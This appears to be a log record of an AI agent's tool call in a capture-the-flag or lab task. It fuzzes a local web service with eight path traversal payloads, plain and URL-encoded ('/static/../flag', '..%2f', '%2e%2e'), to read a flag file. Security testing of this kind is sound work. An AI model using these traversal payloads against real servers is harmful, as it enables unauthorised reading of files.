# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"include-code":"200,301,302,403","max-requests":8,"method":"GET","url":"http://127.0.0.1:32854{{params(p)}}","variables":{"p":["/static/../flag","/static/..%2fflag","/static/%2e%2e/flag","/static/../app/flag","/static/..%2f..%2fflag","/static/css/../../../flag","/static/img/../flag","/static//flag"]}}}
```

